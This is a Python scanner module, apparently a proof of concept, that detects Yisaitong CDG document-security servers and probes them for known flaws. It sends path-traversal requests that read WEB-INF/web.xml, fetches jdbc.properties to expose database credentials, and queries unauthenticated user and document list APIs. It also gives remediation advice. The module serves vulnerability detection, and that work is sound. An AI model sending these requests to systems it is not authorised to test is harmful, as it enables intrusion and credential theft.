"""亿赛通 CDG 电子文档安全 检测 POC

亿赛通 (Yisaitong) CDG 是国内 DLP/电子文档安全管理领域的头部产品，
广泛部署于军工/政府/大型国企，用于文档加密/权限管控/防泄露。
覆盖：
  - 任意文件读取
  - SQL注入 (多处接口)
  - 未授权 API
"""

from typing import Optional
from urllib.parse import urljoin

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL, SEVERITY_HIGH


class YisaitongCDGPOC(BasePOC):
    tags = ["yisaitong", "cdg", "dlp", "java", "info_leak", "military", "cms"]
    name = "亿赛通 CDG 文件读取/SQL注入"
    severity = SEVERITY_CRITICAL
    category = "信息泄露"

    FINGERPRINT_PATHS = [
        "/", "/cdg/", "/cdg/login",
        "/cdg/index.jsp", "/cdg/server/",
        "/cdg/js/", "/cdg/css/",
    ]

    VULN_PATHS = [
        # 任意文件读取
        ("/cdg/server/downloadFile?file=../../WEB-INF/web.xml",
         ["<servlet", "web-app"], "任意文件读取 WEB-INF/web.xml"),
        ("/cdg/server/exportFile?path=../../WEB-INF/web.xml",
         ["<servlet"], "exportFile 任意文件读取"),
        # SQL注入入口（无害探测）
        ("/cdg/server/policy/queryPolicy.jsp", ["policy", "query"], "策略查询接口 (SQLi入口)"),
        ("/cdg/server/role/queryRole.jsp", ["role", "query"], "角色查询接口 (SQLi入口)"),
        ("/cdg/server/audit/queryLog.jsp", ["audit", "log", "query"], "审计日志查询 (SQLi入口)"),
        # 未授权 API
        ("/cdg/api/server/status", ["status", "server"], "服务器状态 API"),
        ("/cdg/api/user/list", ["user", "list"], "用户列表 API"),
        ("/cdg/api/doc/list", ["doc", "list", "file"], "文档列表 API"),
        # 敏感信息
        ("/cdg/WEB-INF/web.xml", ["<servlet", "web-app"], "WEB-INF/web.xml 暴露"),
        ("/cdg/WEB-INF/classes/jdbc.properties", ["jdbc", "password", "url"], "数据库配置泄露"),
    ]

    YST_INDICATORS = [
        "yisaitong", "Yisaitong", "亿赛通",
        "yisaitong.com",
        "/cdg/",
    ]

    async def check(self) -> Optional[bool]:
        target = self.target.url.rstrip("/")

        is_yst = False
        for fp_path in self.FINGERPRINT_PATHS:
            url = urljoin(target, fp_path)
            resp = await self.http.get(url)
            if not resp:
                continue
            text = resp.get("text", "")
            headers = resp.get("headers", {})
            status = resp.get("status", 0)
            if status != 200:
                continue
            combined = text + str(headers)

            if any(ind.lower() in combined.lower() for ind in self.YST_INDICATORS):
                is_yst = True
                break

            server = headers.get("Server", "")
            if any(kw in server for kw in ["yisaitong", "CDG", "Yisaitong"]):
                is_yst = True
                break

            for ck in resp.get("cookies", {}):
                if any(p in ck.upper() for p in ["YST_", "CDG_", "YISAITONG"]):
                    is_yst = True
                    break

            if is_yst:
                break

        if not is_yst:
            return None

        self.logger.log("  [CDG] 检测到亿赛通 CDG，开始漏洞探测...")
        findings = []

        for path, keywords, desc in self.VULN_PATHS:
            url = urljoin(target, path)
            resp = await self.http.get(url, use_cache=False)
            if not resp:
                continue
            text = resp.get("text", "")
            status = resp.get("status", 0)

            if status == 200 and any(kw.lower() in text.lower() for kw in keywords):
                findings.append({"url": url, "desc": desc, "snippet": text[:400]})

        if findings:
            detail_lines = [f"亿赛通 CDG 存在 {len(findings)} 处漏洞/敏感暴露："]
            for f in findings:
                detail_lines.append(f"  - {f['url']} -> {f['desc']}")

            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=self.name,
                severity=SEVERITY_CRITICAL,
                target=target,
                detail="\n".join(detail_lines),
                evidence=findings[0]["snippet"],
                solution=(
                    "1. 联系亿赛通获取最新安全补丁\n"
                    "2. 修复文件下载接口的路径穿越漏洞\n"
                    "3. 对 JSP 查询接口添加参数过滤（防 SQL注入）\n"
                    "4. 对所有 API 接口添加认证\n"
                    "5. 禁止直接访问 WEB-INF 目录"
                ),
            ))
            return True

        self.logger.add_result(ScanResult(
            module="漏洞扫描",
            name=f"{self.name}（指纹确认）",
            severity=SEVERITY_HIGH,
            target=target,
            detail="确认目标为亿赛通 CDG，但未通过无危害探测确认具体漏洞。建议手工验证。",
            evidence="亿赛通 CDG 指纹已确认",
            solution="确认 CDG 版本后手工验证，联系亿赛通获取安全补丁",
        ))
        return True
